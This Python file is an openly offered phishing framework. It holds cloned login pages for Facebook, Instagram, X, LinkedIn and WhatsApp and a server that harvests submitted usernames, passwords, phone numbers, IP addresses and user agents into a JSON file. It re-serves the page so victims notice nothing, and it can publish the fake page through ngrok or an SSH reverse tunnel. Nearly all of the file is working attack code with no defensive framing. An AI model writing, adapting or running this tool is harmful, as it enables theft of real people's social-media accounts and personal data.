#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════╗
║   CHOKLATE BOM  ─  Social Media Phishing Framework      ║
║   Version : 2.0                                         ║
║   Author  : Choklate                                   ║
║   Usage   : python chocolate_bom.py                     ║
╚══════════════════════════════════════════════════════════╝
"""

import os
import sys
import json
import threading
import subprocess
import time
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import parse_qs, urlparse
from datetime import datetime

# ─────────────────────────── Colours ────────────────────────────
class C:
    R  = "\033[91m"; G = "\033[92m"; Y = "\033[93m"
    B  = "\033[94m"; M = "\033[95m"; Cy= "\033[96m"
    W  = "\033[97m"; BR= "\033[1;91m"; BG= "\033[1;92m"
    BY = "\033[1;93m"; BB= "\033[1;94m"; BM= "\033[1;95m"
    BC = "\033[1;96m"; E = "\033[0m"; BD = "\033[1m"

def clr(): os.system("cls" if os.name == "nt" else "clear")

# ─────────────────────────── Banner ─────────────────────────────
BANNER = r"""
   ██████╗██╗  ██╗ ██████╗ ██╗  ██╗██╗      █████╗ ████████╗██████╗ 
  ██╔════╝██║  ██║██╔═══██╗██║ ██╔╝██║     ██╔══██╗╚══██╔══╝██╔══██╗
  ██║     ███████║██║   ██║█████╔╝ ██║     ███████║   ██║   ██████╔╝
  ██║     ██╔══██║██║   ██║██╔═██╗ ██║     ██╔══██║   ██║   ██╔══██╗
  ╚██████╗██║  ██║╚██████╔╝██║  ██╗███████╗██║  ██║   ██║   ██████╔╝
   ╚═════╝╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝   ╚═╝   ╚═════╝ 
  ██████╗  ████╗  
  ██╔══██╗██╔═████╗ 
  ██████╔╝██║██╔██║ 
  ██╔══██╗████╔╝██║ 
  ██████╔╝╚██████╔╝ 
  ╚═════╝  ╚═════╝  
  ─── Social Media Phishing Framework v2.0 ───
"""

# ────────────────────── HTML Templates ──────────────────────────

TPL_FACEBOOK = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Facebook – log in or sign up</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',Helvetica,Arial,sans-serif;background:#f0f2f5;display:flex;justify-content:center;align-items:center;min-height:100vh}
.wrap{display:flex;flex-direction:column;align-items:center;width:100%;max-width:500px;padding:20px}
.logo{color:#1877f2;font-size:56px;font-weight:bold;letter-spacing:-2px;margin-bottom:8px;font-family:'Klavika','Segoe UI',sans-serif}
.tagline{color:#1c1e21;font-size:17px;margin-bottom:24px;text-align:center;line-height:24px}
.card{background:#fff;border-radius:8px;box-shadow:0 2px 4px rgba(0,0,0,.1),0 8px 16px rgba(0,0,0,.1);padding:20px;width:100%;max-width:400px}
.card input[type=text],.card input[type=password]{width:100%;padding:14px 16px;border:1px solid #dddfe2;border-radius:6px;font-size:17px;margin-bottom:12px;outline:none;transition:border .2s}
.card input:focus{border-color:#1877f2;box-shadow:0 0 0 2px #e7f3ff}
.btn-login{width:100%;padding:14px;background:#1877f2;color:#fff;border:none;border-radius:6px;font-size:20px;font-weight:bold;cursor:pointer;margin-bottom:16px;transition:background .2s}
.btn-login:hover{background:#166fe5}
.forgot{text-align:center;margin-bottom:20px}
.forgot a{color:#1877f2;text-decoration:none;font-size:14px}
.forgot a:hover{text-decoration:underline}
.divider{border-bottom:1px solid #dadde1;margin-bottom:20px}
.btn-create{display:block;width:fit-content;margin:0 auto;padding:14px 24px;background:#42b72a;color:#fff;border:none;border-radius:6px;font-size:17px;font-weight:bold;cursor:pointer;text-align:center;transition:background .2s}
.btn-create:hover{background:#36a423}
.new-page{text-align:center;margin-top:28px;font-size:14px;color:#1c1e21}
.new-page b{font-weight:bold}
.footer{margin-top:40px;text-align:center;font-size:12px;color:#8d949e}
.footer span{margin:0 6px;cursor:pointer}
@media(max-width:400px){.card{padding:16px}.logo{font-size:40px}}
</style>
</head>
<body>
<div class="wrap">
    <div class="logo">facebook</div>
    <p class="tagline">Connect with friends and the world around you on Facebook.</p>
    <form method="POST" action="/login">
        <div class="card">
            <input type="text" name="email" placeholder="Email or phone number" autocomplete="off" required>
            <input type="password" name="password" placeholder="Password" autocomplete="off" required>
            <button type="submit" class="btn-login">Log In</button>
            <div class="forgot"><a href="#">Forgot password?</a></div>
            <div class="divider"></div>
            <center><button type="button" class="btn-create" onclick="alert('Create account feature')">Create new account</button></center>
        </div>
    </form>
    <p class="new-page"><b>Create a Page</b> for a celebrity, brand or business.</p>
    <div class="footer">
        <span>English (UK)</span><span>|</span>
        <span>Sign Up</span><span>|</span>
        <span>Login</span><span>|</span>
        <span>Messenger</span><span>|</span>
        <span>Facebook Lite</span><span>|</span>
        <span>Watch</span>
    </div>
</div>
</body>
</html>"""

TPL_INSTAGRAM = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Instagram</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:#fafafa;display:flex;justify-content:center;align-items:center;min-height:100vh}
.container{display:flex;gap:32px;align-items:center;flex-wrap:wrap;justify-content:center;padding:20px}
.phone-mock{width:380px;height:580px;background:linear-gradient(135deg,#feda75,#fa7e1e,#d62976,#962fbf,#4f5bd5);border-radius:40px;display:flex;align-items:center;justify-content:center;position:relative;overflow:hidden}
.phone-inner{width:340px;height:540px;background:#fff;border-radius:32px;display:flex;align-items:center;justify-content:center;flex-direction:column;gap:10px}
.phone-inner .ig-logo-big{font-family:'Grand Hotel',cursive;font-size:48px;background:linear-gradient(45deg,#feda75,#d62976,#962fbf);-webkit-background-clip:text;-webkit-text-fill-color:transparent;background-clip:text}
.right-panel{width:350px}
.card{background:#fff;border:1px solid #dbdbdb;border-radius:1px;padding:40px 40px 24px;text-align:center;margin-bottom:10px}
.ig-logo{font-family:'Grand Hotel',cursive;font-size:36px;color:#262626;margin-bottom:20px}
.card input{width:100%;padding:9px 8px;background:#fafafa;border:1px solid #dbdbdb;border-radius:3px;font-size:13px;margin-bottom:8px;outline:none;text-align:center;color:#262626}
.card input:focus{border-color:#a8a8a8}
.btn-ig{width:100%;padding:7px 16px;background:#0095f6;color:#fff;border:none;border-radius:8px;font-size:14px;font-weight:600;cursor:pointer;margin-top:8px;transition:background .2s}
.btn-ig:hover{background:#1877f2}
.or-sep{display:flex;align-items:center;margin:18px 0;gap:16px}
.or-sep .line{flex:1;height:1px;background:#dbdbdb}
.or-sep span{color:#8e8e8e;font-size:13px;font-weight:600;text-transform:uppercase}
.fb-login{color:#385185;font-size:14px;font-weight:600;cursor:pointer;display:flex;align-items:center;justify-content:center;gap:6px;margin-bottom:4px}
.forgot-ig{text-align:center;margin-top:16px}
.forgot-ig a{color:#0095f6;text-decoration:none;font-size:12px}
.signup-card{background:#fff;border:1px solid #dbdbdb;padding:20px;text-align:center;font-size:14px}
.signup-card a{color:#0095f6;text-decoration:none;font-weight:600}
.app-links{text-align:center;margin-top:20px;font-size:14px;color:#262626}
.app-links img{height:40px;margin:8px 4px;cursor:pointer}
.app-btns{display:flex;justify-content:center;gap:8px;margin-top:12px}
.app-btns .abtn{padding:8px 16px;background:#000;color:#fff;border-radius:8px;font-size:12px;cursor:pointer}
@media(max-width:750px){.phone-mock{display:none}.right-panel{width:100%;max-width:350px}}
</style>
</head>
<body>
<div class="container">
    <div class="phone-mock">
        <div class="phone-inner">
            <div class="ig-logo-big">Instagram</div>
        </div>
    </div>
    <div class="right-panel">
        <div class="card">
            <div class="ig-logo">Instagram</div>
            <form method="POST" action="/login">
                <input type="text" name="username" placeholder="Phone number, username, or email" required autocomplete="off">
                <input type="password" name="password" placeholder="Password" required autocomplete="off">
                <button type="submit" class="btn-ig">Log in</button>
            </form>
            <div class="or-sep"><div class="line"></div><span>OR</span><div class="line"></div></div>
            <div class="fb-login">📘 Log in with Facebook</div>
            <div class="forgot-ig"><a href="#">Forgot password?</a></div>
        </div>
        <div class="signup-card">Don't have an account? <a href="#">Sign up</a></div>
        <div class="app-links">
            Get the app.
            <div class="app-btns">
                <div class="abtn"> App Store</div>
                <div class="abtn">▶ Google Play</div>
            </div>
        </div>
    </div>
</div>
</body>
</html>"""

TPL_TWITTER = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>X / Login</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Helvetica,sans-serif;background:#000;color:#e7e9ea;display:flex;justify-content:center;align-items:center;min-height:100vh}
.container{width:100%;max-width:400px;padding:20px}
.x-logo{text-align:center;margin-bottom:40px}
.x-logo svg{width:36px;height:36px;fill:#fff}
h1{font-size:40px;font-weight:bold;margin-bottom:24px;color:#e7e9ea}
form{display:flex;flex-direction:column;gap:20px}
.field{position:relative}
.field input{width:100%;padding:20px 8px 8px;background:transparent;border:1px solid #tfo;border-radius:4px;color:#e7e9ea;font-size:16px;outline:none;transition:border .2s}
.field input:focus{border-color:#1d9bf0;border-width:2px}
.field label{position:absolute;left:8px;top:18px;color:#71767b;font-size:16px;transition:all .2s;pointer-events:none}
.field input:focus+label,.field input:not(:placeholder-shown)+label{top:6px;font-size:12px;color:#1d9bf0}
.btn-tw{width:100%;padding:14px;background:#eff3f4;color:#0f1419;border:none;border-radius:9999px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:4px;transition:background .2s}
.btn-tw:hover{background:#d7dbdc}
.divider-or{display:flex;align-items:center;gap:12px;margin:8px 0}
.divider-or .ln{flex:1;height:1px;background:#2f3336}
.divider-or span{color:#71767b;font-size:15px}
.btn-google{width:100%;padding:11px;background:transparent;color:#e7e9ea;border:1px solid #536471;border-radius:9999px;font-size:15px;font-weight:500;cursor:pointer;display:flex;align-items:center;justify-content:center;gap:8px;transition:background .2s}
.btn-google:hover{background:rgba(29,155,240,.1)}
.signup-text{text-align:center;margin-top:24px;font-size:15px;color:#71767b}
.signup-text a{color:#1d9bf0;text-decoration:none}
.forgot-link{text-align:center;margin-top:16px}
.forgot-link a{color:#1d9bf0;text-decoration:none;font-size:14px}
.foot{margin-top:32px;display:flex;flex-wrap:wrap;justify-content:center;gap:12px;font-size:13px;color:#71767b}
.foot span{cursor:pointer}.foot span:hover{text-decoration:underline}
</style>
</head>
<body>
<div class="container">
    <div class="x-logo">
        <svg viewBox="0 0 24 24"><path d="M18.244 2.25h3.308l-7.227 8.26 8.502 11.24H16.17l-5.214-6.817L4.99 21.75H1.68l7.73-8.835L1.254 2.25H8.08l4.713 6.231zm-1.161 17.52h1.833L7.084 4.126H5.117z"/></svg>
    </div>
    <h1>Sign in to X</h1>
    <form method="POST" action="/login">
        <div class="field">
            <input type="text" name="username" placeholder=" " required autocomplete="off">
            <label>Phone, email, or username</label>
        </div>
        <button type="submit" class="btn-tw">Next</button>
    </form>
    <div class="divider-or"><div class="ln"></div><span>or</span><div class="ln"></div></div>
    <button class="btn-google" onclick="alert('Google login')">🔵 Sign in with Google</button>
    <p class="forgot-link"><a href="#">Forgot password?</a></p>
    <p class="signup-text">Don't have an account? <a href="#">Sign up</a></p>
    <div class="foot">
        <span>About</span><span>Terms</span><span>Privacy</span>
        <span>Cookie</span><span>Accessibility</span>
    </div>
</div>
</body>
</html>"""

TPL_LINKEDIN = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>LinkedIn: Log In or Sign Up</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:#f3f2ef;display:flex;flex-direction:column;align-items:center;min-height:100vh}
.nav{width:100%;background:#fff;padding:12px 24px;display:flex;align-items:center;box-shadow:0 1px 2px rgba(0,0,0,.1);margin-bottom:30px}
.li-logo{display:flex;align-items:center;gap:4px}
.li-logo .sq{width:34px;height:34px;background:#0a66c2;border-radius:4px;display:flex;align-items:center;justify-content:center;color:#fff;font-weight:bold;font-size:22px;font-family:Georgia,serif}
.nav-right{margin-left:auto;display:flex;gap:16px;font-size:14px}
.nav-right a{color:#666;text-decoration:none}.nav-right a:hover{color:#0a66c2}
.main-card{background:#fff;border-radius:8px;box-shadow:0 4px 12px rgba(0,0,0,.15);padding:32px;width:100%;max-width:400px;margin-bottom:16px}
.main-card h1{font-size:26px;font-weight:400;color:#8f9092;text-align:center;margin-bottom:24px;line-height:1.3}
.main-card input{width:100%;padding:14px 16px;border:1px solid #8f9092;border-radius:4px;font-size:15px;margin-bottom:16px;outline:none;transition:border .2s}
.main-card input:focus{border-color:#0a66c2;box-shadow:0 0 0 1px #0a66c2}
.btn-li{width:100%;padding:12px;background:#0a66c2;color:#fff;border:none;border-radius:24px;font-size:16px;font-weight:600;cursor:pointer;margin-bottom:16px;transition:background .2s}
.btn-li:hover{background:#004182}
.sep-text{text-align:center;color:#8f9092;font-size:14px;margin-bottom:16px;position:relative}
.sep-text::before,.sep-text::after{content:'';position:absolute;top:50%;width:42%;height:1px;background:#d9d9d9}
.sep-text::before{left:0}.sep-text::after{right:0}
.btn-google-li{width:100%;padding:10px;background:#fff;color:#666;border:1px solid #8f9092;border-radius:24px;font-size:15px;cursor:pointer;display:flex;align-items:center;justify-content:center;gap:8px;margin-bottom:16px;transition:background .15s}
.btn-google-li:hover{background:#f8f7f3}
.forgot-li{text-align:center;margin-bottom:4px}
.forgot-li a{color:#0a66c2;text-decoration:none;font-size:14px;font-weight:600}
.signup-card{background:#fff;border-radius:8px;box-shadow:0 4px 12px rgba(0,0,0,.1);padding:16px;text-align:center;width:100%;max-width:400px;margin-bottom:30px}
.signup-card a{color:#0a66c2;text-decoration:none;font-weight:600;font-size:16px}
.foot-li{margin-top:auto;padding:16px;text-align:center;font-size:12px;color:#8f9092;display:flex;flex-wrap:wrap;justify-content:center;gap:16px}
</style>
</head>
<body>
<div class="nav">
    <div class="li-logo"><div class="sq">in</div></div>
    <div class="nav-right"><a href="#">User</a><a href="#">Password</a></div>
</div>
<div class="main-card">
    <h1>Make the most of your professional life</h1>
    <form method="POST" action="/login">
        <input type="text" name="email" placeholder="Email or Phone" required autocomplete="off">
        <input type="password" name="password" placeholder="Password" required autocomplete="off">
        <button type="submit" class="btn-li">Sign in</button>
    </form>
    <div class="sep-text">or</div>
    <button class="btn-google-li" onclick="alert('Google sign in')">🔴 Continue with Google</button>
    <p class="forgot-li"><a href="#">Forgot password?</a></p>
</div>
<div class="signup-card">New to LinkedIn? <a href="#">Join now</a></div>
<div class="foot-li">
    <span>General</span><span>Business Services</span><span>Directory</span>
    <span>Members</span><span>Partners</span>
</div>
</body>
</html>"""

TPL_WHATSAPP = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>WhatsApp Web</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:#eae6df;display:flex;flex-direction:column;height:100vh}
.top-bar{height:120px;background:#00a884;position:fixed;top:0;width:100%;z-index:0}
.container{display:flex;justify-content:center;align-items:center;flex:1;margin-top:60px;z-index:1;padding:20px}
.login-card{background:#fff;border-radius:4px;box-shadow:0 2px 10px rgba(0,0,0,.12);padding:38px 32px;width:100%;max-width:460px;text-align:center}
.wa-logo{display:flex;align-items:center;justify-content:center;gap:8px;margin-bottom:28px}
.wa-logo .icon{width:44px;height:44px;background:#00a884;border-radius:50%;display:flex;align-items:center;justify-content:center;font-size:24px;color:#fff}
.wa-logo span{font-size:22px;color:#41525d;font-weight:500}
.login-card h2{color:#41525d;font-size:20px;font-weight:500;margin-bottom:8px}
.login-card p{color:#667781;font-size:14px;margin-bottom:28px;line-height:1.5}
.form-group{text-align:left;margin-bottom:20px}
.form-group label{display:block;color:#00a884;font-size:13px;margin-bottom:6px;font-weight:500}
.form-group input,.form-group select{width:100%;padding:10px 12px;border:none;border-bottom:2px solid #d9d9d9;font-size:15px;outline:none;background:transparent;transition:border .2s}
.form-group input:focus,.form-group select:focus{border-bottom-color:#00a884}
.phone-row{display:flex;gap:8px}
.phone-row select{width:100px;flex-shrink:0}
.btn-wa{width:100%;padding:13px;background:#00a884;color:#fff;border:none;border-radius:3px;font-size:15px;font-weight:600;cursor:pointer;margin-top:8px;text-transform:uppercase;letter-spacing:.5px;transition:background .2s}
.btn-wa:hover{background:#017561}
.terms{margin-top:24px;font-size:12px;color:#667781;line-height:1.5}
.terms a{color:#00a884;text-decoration:none}
</style>
</head>
<body>
<div class="top-bar"></div>
<div class="container">
    <div class="login-card">
        <div class="wa-logo"><div class="icon">💬</div><span>WhatsApp</span></div>
        <h2>Enter your phone number</h2>
        <p>WhatsApp may send an SMS message to verify your number. Message and data rates may apply.</p>
        <form method="POST" action="/login">
            <div class="form-group phone-row">
                <select name="country_code">
                    <option value="+1">🇺🇸 +1</option>
                    <option value="+44">🇬🇧 +44</option>
                    <option value="+91" selected>🇮🇳 +91</option>
                    <option value="+61">🇦🇺 +61</option>
                    <option value="+49">🇩🇪 +49</option>
                    <option value="+33">🇫🇷 +33</option>
                </select>
                <input type="text" name="phone" placeholder="Phone number" required autocomplete="off">
            </div>
            <div class="form-group">
                <label>Your Name</label>
                <input type="text" name="name" placeholder="Your name" required autocomplete="off">
            </div>
            <button type="submit" class="btn-wa">Next →</button>
        </form>
        <p class="terms">By using WhatsApp you agree to our <a href="#">Terms & Privacy Policy</a>.</p>
    </div>
</div>
</body>
</html>"""

# ───────────── Template Registry ──────────────────────
TEMPLATES = {
    "1": {"name": "Facebook",  "color": C.B,  "html": TPL_FACEBOOK},
    "2": {"name": "Instagram", "color": C.M,  "html": TPL_INSTAGRAM},
    "3": {"name": "Twitter/X", "color": C.W,  "html": TPL_TWITTER},
    "4": {"name": "LinkedIn",  "color": C.BB, "html": TPL_LINKEDIN},
    "5": {"name": "WhatsApp",  "color": C.G,  "html": TPL_WHATSAPP},
}

# ────────────── Captured Credentials Store ────────────
captured = []

def save_creds(data):
    captured.append(data)
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    entry = f"[{ts}] {data['platform']} → User: {data.get('user','?')}  Pass: {data.get('pass','?')}"
    print(f"\n  {C.BR}  🔑 CAPTURED:{C.E} {C.Y}{entry}{C.E}")
    # Save to file
    with open("chocolate_bom_captured.json", "a") as f:
        json.dump(data, f)
        f.write("\n")

# ────────────── HTTP Request Handler ──────────────────
class PhishHandler(BaseHTTPRequestHandler):
    platform_name = "Unknown"
    page_html = "<h1>Phishing Page</h1>"

    def log_message(self, fmt, *args):
        pass  # suppress default logging

    def _send(self, code, ctype, body):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        parsed = urlparse(self.path)
        if parsed.path in ("/", "/index", "/login"):
            body = self.page_html.encode("utf-8")
            self._send(200, "text/html; charset=utf-8", body)
        else:
            self._send(200, "text/html; charset=utf-8", self.page_html.encode("utf-8"))

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length).decode("utf-8") if length else ""
        params = parse_qs(raw)

        # Extract credentials based on platform
        user = (params.get("email") or params.get("username") or params.get("phone", [""]))[0]
        pwd  = (params.get("password", [""]))[0]
        name = (params.get("name", [""]))[0]
        cc   = (params.get("country_code", [""]))[0]

        cred = {
            "timestamp": datetime.now().isoformat(),
            "platform": self.platform_name,
            "user": user,
            "pass": pwd,
            "ip": self.client_address[0],
            "user_agent": self.headers.get("User-Agent", ""),
        }
        if name: cred["name"] = name
        if cc:   cred["country_code"] = cc

        save_creds(cred)

        # Redirect back to login page (victim sees no change)
        body = self.page_html.encode("utf-8")
        self._send(200, "text/html; charset=utf-8", body)

# ────────────── Ngrok Tunnel Manager ──────────────────
def get_public_url(port):
    """Try to create a public tunnel via ngrok or serveo."""
    # Method 1: Try ngrok
    try:
        proc = subprocess.Popen(
            ["ngrok", "http", str(port), "--log=off", "-quiet"],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE
        )
        time.sleep(4)
        import urllib.request
        req = urllib.request.Request("http://127.0.0.1:4040/api/tunnels")
        with urllib.request.urlopen(req, timeout=5) as resp:
            data = json.loads(resp.read())
            tunnels = data.get("tunnels", [])
            for t in tunnels:
                if t["proto"] == "https":
                    return t["public_url"], proc
    except Exception:
        pass

    # Method 2: Try serveo (ssh-based, no install needed)
    try:
        proc = subprocess.Popen(
            ["ssh", "-R", f"80:localhost:{port}", "-o", "StrictHostKeyChecking=no",
             "-o", "ServerAliveInterval=30", "no@serveo.net"],
            stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE
        )
        time.sleep(5)
        out = proc.stderr.read(1).decode() if proc.stderr else ""
        # serveo prints the URL to stderr — we can't easily read it non-blocking
        # So we construct a guess (not reliable but worth trying)
        print(f"  {C.Y}  [!] Serveo tunnel started. Check your SSH output for the URL.{C.E}")
        return f"http://localhost:{port}", proc
    except Exception:
        pass

    # Fallback: no tunnel
    return None, None

# ────────────── Main Server Thread ────────────────────
def start_server(port, platform_name, html):
    PhishHandler.platform_name = platform_name
    PhishHandler.page_html = html
    server = HTTPServer(("0.0.0.0", port), PhishHandler)
    server.serve_forever()

# ────────────── Live Credential Viewer ────────────────
def live_viewer():
    """Continuously show new captured credentials."""
    last_count = 0
    while True:
        time.sleep(1)
        if len(captured) > last_count:
            for c in captured[last_count:]:
                print(f"\n  {C.BG}┌── CAPTURED CREDENTIAL ──────────────────────{C.E}")
                print(f"  {C.BG}│{C.E} Platform : {C.Y}{c['platform']}{C.E}")
                print(f"  {C.BG}│{C.E} User     : {C.Y}{c.get('user','N/A')}{C.E}")
                print(f"  {C.BG}│{C.E} Password : {C.Y}{c.get('pass','N/A')}{C.E}")
                if c.get("name"):
                    print(f"  {C.BG}│{C.E} Name     : {C.Y}{c['name']}{C.E}")
                print(f"  {C.BG}│{C.E} IP       : {C.Y}{c.get('ip','N/A')}{C.E}")
                print(f"  {C.BG}│{C.E} Time     : {C.Y}{c['timestamp'][:19]}{C.E}")
                ua = c.get("user_agent", "")
                if len(ua) > 60: ua = ua[:60] + "…"
                print(f"  {C.BG}│{C.E} Agent    : {C.Y}{ua}{C.E}")
                print(f"  {C.BG}└─────────────────────────────────────{C.E}")
            last_count = len(captured)

# ────────────── Menu / UI ─────────────────────────────
def show_banner():
    clr()
    print(f"{C.BR}{BANNER}{C.E}")
    print(f"  {C.Y}── Social Media Phishing Framework v2.0 ──{C.E}\n")

def select_platform():
    print(f"  {C.W}Select a social media platform to clone:{C.E}\n")
    for key, tpl in TEMPLATES.items():
        print(f"    {C.Y}[{key}]{C.E}  {tpl['color']}{tpl['name']}{C.E}")
    print()
    while True:
        choice = input(f"  {C.BC}▶ Enter choice [1-5]:{C.E} ").strip()
        if choice in TEMPLATES:
            return TEMPLATES[choice]
        print(f"  {C.R}✗ Invalid choice. Try again.{C.E}")

def select_port():
    print(f"\n  {C.W}Select server port:{C.E}")
    print(f"    {C.Y}[1]{C.E}  8080  (default)")
    print(f"    {C.Y}[2]{C.E}  80")
    print(f"    {C.Y}[3]{C.E}  Custom")
    c = input(f"  {C.BC}▶ Enter choice [1-3]:{C.E} ").strip()
    if c == "1": return 8080
    if c == "2": return 80
    if c == "3":
        while True:
            try:
                p = int(input(f"  {C.BC}▶ Enter port:{C.E} ").strip())
                if 1 <= p <= 65535: return p
            except ValueError:
                pass
            print(f"  {C.R}✗ Invalid port.{C.E}")
    return 8080

def ask_tunnel():
    print(f"\n  {C.W}Expose via public tunnel?{C.E}")
    print(f"    {C.Y}[1]{C.E}  Yes – use ngrok/serveo (requires ngrok installed)")
    print(f"    {C.Y}[2]{C.E}  No  – local network only")
    c = input(f"  {C.BC}▶ Enter choice [1-2]:{C.E} ").strip()
    return c == "1"

# ────────────── Main Entry Point ──────────────────────
def main():
    try:
        show_banner()
        platform = select_platform()
        port = select_port()
        use_tunnel = ask_tunnel()

        print(f"\n  {C.G}✓ Selected :{C.E} {platform['color']}{platform['name']}{C.E}")
        print(f"  {C.G}✓ Port     :{C.E} {port}")

        # Start server in background thread
        srv_thread = threading.Thread(
            target=start_server, args=(port, platform["name"], platform["html"]),
            daemon=True
        )
        srv_thread.start()
        time.sleep(1)

        # Public URL
        public_url = f"http://localhost:{port}"
        if use_tunnel:
            print(f"\n  {C.Y}⏳ Setting up public tunnel...{C.E}")
            url, proc = get_public_url(port)
            if url:
                public_url = url
                print(f"  {C.G}✓ Public URL:{C.E} {C.BG}{public_url}{C.E}")
            else:
                print(f"  {C.R}✗ Tunnel failed. Using local IP instead.{C.E}")
                # Try to get local IP
                import socket
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                try:
                    s.connect(("8.8.8.8", 80))
                    ip = s.getsockname()[0]
                    public_url = f"http://{ip}:{port}"
                except Exception:
                    ip = "localhost"
                    public_url = f"http://localhost:{port}"
                finally:
                    s.close()
                print(f"  {C.G}✓ Network URL:{C.E} {C.BG}{public_url}{C.E}")
        else:
            import socket
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            try:
                s.connect(("8.8.8.8", 80))
                ip = s.getsockname()[0]
                public_url = f"http://{ip}:{port}"
            except Exception:
                ip = "localhost"
                public_url = f"http://localhost:{port}"
            finally:
                s.close()

        print(f"\n  {C.BR}{'═'*56}{C.E}")
        print(f"  {C.BG}  CHOKLATE BOM is LIVE!{C.E}")
        print(f"  {C.BR}{'═'*56}{C.E}")
        print(f"\n  {C.W}  🎯 Phishing URL:{C.E} {C.BG}{public_url}/login{C.E}")
        print(f"  {C.W}  📋 Platform   :{C.E} {platform['color']}{platform['name']}{C.E}")
        print(f"\n  {C.Y}  Waiting for victims to submit credentials...{C.E}")
        print(f"  {C.Y}  Press Ctrl+C to stop the server.{C.E}\n")

        # Start live credential viewer thread
        viewer = threading.Thread(target=live_viewer, daemon=True)
        viewer.start()

        # Keep main thread alive
        while True:
            time.sleep(1)

    except KeyboardInterrupt:
        print(f"\n\n  {C.R}  ✗ Server stopped.{C.E}")
        if captured:
            print(f"  {C.Y}  📊 Total credentials captured: {len(captured)}{C.E}")
            print(f"  {C.Y}  💾 Saved to: chocolate_bom_captured.json{C.E}")
        print()
        sys.exit(0)

if __name__ == "__main__":
    main()
